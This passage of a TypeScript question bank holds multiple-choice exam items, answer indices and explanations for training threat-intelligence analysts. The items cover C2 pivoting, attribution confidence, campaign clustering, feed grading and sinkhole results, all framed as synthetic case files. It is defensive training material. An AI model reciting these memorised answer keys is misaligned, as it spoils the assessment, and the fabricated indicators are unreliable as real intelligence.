  },
  {
    topic: 'Investigation — Intel Pivoting',
    q: 'The malware analysis of one sample yields C2 domains but no registration overlap with the actor\u2019s known set. Which next pivot follows the evidence, given the C2 domains\u2019 WHOIS below?',
    options: [
      'Pivot on shared hosting (AS 204999) and reused TLS cert pattern (0xA41xxx) via CT logs to enumerate sister C2 domains.',
      'Conclude immediately that the sample belongs to a separate actor because registrar names and privacy WHOIS diverged.',
      'Halt infrastructure pivoting completely because privacy-shielded WHOIS eliminates all discoverable hosting relationships.',
      'Pivot primarily on PE compile timestamps across samples, since build-time headers outrank hosting and TLS fingerprints.',
    ],
    answer: 0,
    explain: 'Follow the signal layer that leaked: registrars were varied and privacy-shielded, yet *both* domains share AS 204999 and the identical intermediate CA / `0xA41xxx` serial pattern. Certificate Transparency logs plus hosting-ASN pivots enumerate related infrastructure regardless of WHOIS privacy. Compile timestamps are trivially spoofed folklore.',
    caseFile: {
      scenario: 'Sample "invoice-2841.exe" from a finance phishing lure: the C2 domains show a distinctive shared pattern.',
      artifacts: [
        {
          label: 'C2 WHOIS + TLS detail (synthetic training data)',
          kind: 'other',
          content: [
            'c2-alpha.net: registrar A (privacy-shielded) · hosted at AS 204999 (bulletproof)',
            'c2-beta.org:  registrar B (privacy-shielded) · hosted at AS 204999 (same hoster)',
            'shared TLS: same intermediate CA, serial pattern 0xA41xxx, reused across both domains',
            'known actor set: 3 domains, different hoster (AS 205001), different cert pattern',
          ].join('\n'),
        },
      ],
    },
  },
]

const INV_CTI_L3X_RAW: ExamQuestion[] = [
  {
    topic: 'Investigation — Attribution Support',
    q: 'The evidence set: TTP overlap with a known cluster, one shared registrar account, and malware compiled in a UTC+3 timezone. Which attribution statement is correctly hedged for a leadership product?',
    options: [
      '"High confidence: FISHERTIDE executed this operation," because TTPs, registrar reuse, and UTC+3 timestamps prove identity.',
      '"Low confidence: attribution unsupported," because shared registrar accounts carry no analytic weight without leaked chat logs.',
      '"Operator physically resides in UTC+3," anchoring geographic attribution on six consistent PE build-time timezone offsets.',
      '"Moderate confidence: consistent with FISHERTIDE" (TTPs + shared registrar); treat UTC+3 as weak and note open gaps.',
    ],
    answer: 3,
    explain: 'Leadership attribution requires calibrated estimative language: **moderate confidence** of consistency with unnamed cluster `FISHERTIDE` rests on overlapping TTPs plus a genuine operational link (shared registrar account). Build-time UTC+3 offsets are easily spoofed or inherited from defaults, so downgrade them and state what evidence would raise confidence or name an operator.',
    caseFile: {
      scenario: 'You must write the attribution paragraph for the quarterly threat-landscape product.',
      artifacts: [
        {
          label: 'Evidence summary (synthetic training data)',
          kind: 'other',
          content: [
            'TTPs: full overlap with cluster "FISHERTIDE" (phishing-first, AiTM, credential trade)',
            'registrar: one account shared by 2 known-cluster domains and 2 new domains',
            'malware build timestamps: UTC+3 offset across 6 builds',
            'cluster FISHERTIDE prior assessment: moderate confidence, unnamed operator',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Campaign Analysis',
    q: 'Three victim organizations report the same credential-harvesting kit. Your assignment: cluster the campaigns and state what unifies them. Which conclusion does the evidence support?',
    options: [
      'One single intrusion campaign across all three victims, proving one crew executed every stage under one central tasking.',
      'Shared-tooling cluster (identical kit + AS 204999) with distinct lures/drops; campaign-level link remains undetermined.',
      'Three wholly unrelated opportunistic incidents, because commodity credential kits never justify cross-victim clustering.',
      'Confirmed state-sponsored intelligence operation, inferred from multi-sector targeting across banking, retail, and industry.',
    ],
    answer: 1,
    explain: 'Separate *tooling* from *operation*: identical kit hash (`X7f...9e2`) and shared hoster (`AS 204999`) justify a tooling-common cluster (and note A & B share drop market X), while divergent victim lures, staggered dates, distinct C2 domains, and market Y for C leave single-campaign identity undetermined. Multi-sector credential theft does not establish state sponsorship.',
    caseFile: {
      scenario: 'Sector peers compare notes after a sharing-community meet: same kit, three victims, different lures.',
      artifacts: [
        {
          label: 'Victim comparison (synthetic training data)',
          kind: 'other',
          content: [
            'victim A (bank): lure theme "loan document" · kit hash: X7f...9e2 · Jan 14–16',
            'victim B (manuf): lure "payroll update" · kit hash: X7f...9e2 (identical) · Jan 21–24',
            'victim C (retail): lure "HR policy" · kit hash: X7f...9e2 (identical) · Feb 02–05',
            'C2 per victim: distinct domains, same bulletproof hoster (AS 204999)',
            'credential drops: A → market X, B → market X, C → market Y',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Attribution Support',
    q: 'The sharing community reports the actor\u2019s registration pattern: two-character hyphenated names + a privacy registrar. Your search finds 214 matching domains. What is the correct next analytic step?',
    options: [
      'Publish all 214 matching domains directly to the blocking feed, because pattern matches prove actor ownership definitively.',
      'Discard the pattern completely as unusable, relying exclusively on manual visual reading of individual newly registered names.',
      'Measure selectivity/base rate (3,140 benign collisions vs 38 known-bad) and filter to higher-specificity candidate traits.',
      'Forward all 214 raw domains directly to law enforcement for immediate global takedown before running benign validation.',
    ],
    answer: 2,
    explain: 'Base-rate discipline prevents sweeping collateral blocks: the regex + registrar + NS pattern matches **3,140 benign registrations** alongside 38 known-malicious ones. Quantify discriminating power (precision/specificity across known-bad vs known-benign corpora) and add tighter features before labeling any of the 214 hits as actor infrastructure.',
    caseFile: {
      scenario: 'The community-shared registration pattern returns a larger candidate set than expected.',
      artifacts: [
        {
          label: 'Pattern search results (synthetic training data)',
          kind: 'other',
          content: [
            'pattern: ^[a-z]{2}-[a-z]{2,4}\\.(net|org|com)$ + registrar "privacypro" + NS dnsbox-pro',
            'matches: 214 domains (age: 30–120 days)',
            'base-rate check: same pattern in the benign-new-domains corpus: 3,140 of 1.2M registrations',
            'community-set known-malicious domains matching the full pattern: 38',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Feed Grading',
    q: 'You grade two feeds. Feed A: 60% precision after disposition, 5-minute latency. Feed B: 95% precision, 4-hour latency. The use case is blocking active C2 callbacks. Which is correct, and what does it reveal about feed grading itself?',
    options: [
      'Choose Feed A for live blocking (5-min latency fits minutes-scale callbacks); route Feed B (95% precision) to retro-hunting.',
      'Choose Feed B for live blocking universally, because 95% precision always outranks ingestion latency across every SOC task.',
      'Choose Feed B because pre-scheduling automated queries four hours ahead eliminates latency during novel active callbacks.',
      'Reject both feeds completely for C2 defense, restricting external intelligence solely to annual strategic executive briefs.',
    ],
    answer: 0,
    explain: 'Feed grading is **mission-relative**, never a single leaderboard score. Active C2 callback blocking happens inside minutes—Feed B\'s 4-hour delay misses the intrusion window entirely, so route Feed A (5 min) to live blocking/alerting and Feed B (95% precision) to retro-hunting and longer-window sweeps where analyst time per false lead dominates.',
    caseFile: {
      scenario: 'The annual feed budget covers one premium slot. The ops lead wants the "best" single feed for C2 blocking.',
      artifacts: [
        {
          label: 'Feed scorecards (synthetic training data)',
          kind: 'other',
          content: [
            'feed A: precision-after-disposition 60% · latency 5 min · coverage: commodity + one APT family',
            'feed B: precision 95% · latency 4 h · coverage: APT-heavy, curated',
            'mission: block active C2 callbacks (window: minutes after first beacon)',
            'secondary mission: retro-hunt after incidents (window: weeks)',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Operationalization',
    q: 'The takedown of the actor\u2019s C2 sinkholed the domains. Two weeks later, some of YOUR endpoints start contacting the sinkhole. What is the correct intelligence read, and the product it drives?',
    options: [
      'Nine newly infected endpoints emerged after takedown; open fresh initial-access cases centered on this week\u2019s mail logs.',
      'Orphaned pre-takedown implants exposed by the sinkhole; sweep all 9 hosts for persistence and measure prior dwell time.',
      'Benign sinkhole routing artifact: internal callbacks toward law-enforcement sinkhole IPs carry zero remediation urgency.',
      'Active C2 resurgence on seized domains: the adversary hijacked sinkhole DNS records to restart a brand-new live campaign.',
    ],
    answer: 1,
    explain: 'A sinkhole exposes *existing* infections rather than creating new ones: EDR already shows the implant running 22+ days ago (pre-dating the takedown by a week). Orphaned beacons turn silent compromises into a concrete host census—drive immediate persistence sweeps on all 9 hosts AND quantify undetected dwell time to close the monitoring gap.',
    caseFile: {
      scenario: 'Two weeks post-takedown: the sinkhole operator shares the client list; 9 of your endpoints appear.',
      artifacts: [
        {
          label: 'Sinkhole census (synthetic training data)',
          kind: 'other',
          content: [
            'sinkhole client list: 9 internal IPs, first sinkhole contact 11–14 days post-takedown',
            'beacon pattern per client: fixed 4-hour interval (same as the pre-takedown C2 loop)',
            'EDR history for 3 sampled clients: no alerts pre-takedown, but process telemetry shows',
            '  the implant binary running 22+ days ago (pre-dating the takedown by a week)',
          ].join('\n'),
        },
      ],
    },
  },
]


// balanced exports — deterministic key spread, same contract as the banks
export const INV_MEDIUM_PLUS = balanceCaseSet('v156-medium-plus', INV_MEDIUM_PLUS_RAW)
export const INV_HARD_PLUS = balanceCaseSet('v156-hard-plus', INV_HARD_PLUS_RAW)
export const INV_WIRE_L1 = balanceCaseSet('v156-wire-l1', INV_WIRE_L1_RAW)
export const INV_WIRE_L2X = balanceCaseSet('v156-wire-l2x', INV_WIRE_L2X_RAW)
export const INV_WIRE_L3X = balanceCaseSet('v156-wire-l3x', INV_WIRE_L3X_RAW)
export const INV_CLOUD_L2X = balanceCaseSet('v156-cloud-l2x', INV_CLOUD_L2X_RAW)
export const INV_CLOUD_L3X = balanceCaseSet('v156-cloud-l3x', INV_CLOUD_L3X_RAW)
export const INV_DET_L2X = balanceCaseSet('v156-det-l2x', INV_DET_L2X_RAW)
export const INV_DET_L3X = balanceCaseSet('v156-det-l3x', INV_DET_L3X_RAW)
export const INV_CTI_L2X = balanceCaseSet('v156-cti-l2x', INV_CTI_L2X_RAW)
export const INV_CTI_L3X = balanceCaseSet('v156-cti-l3x', INV_CTI_L3X_RAW)
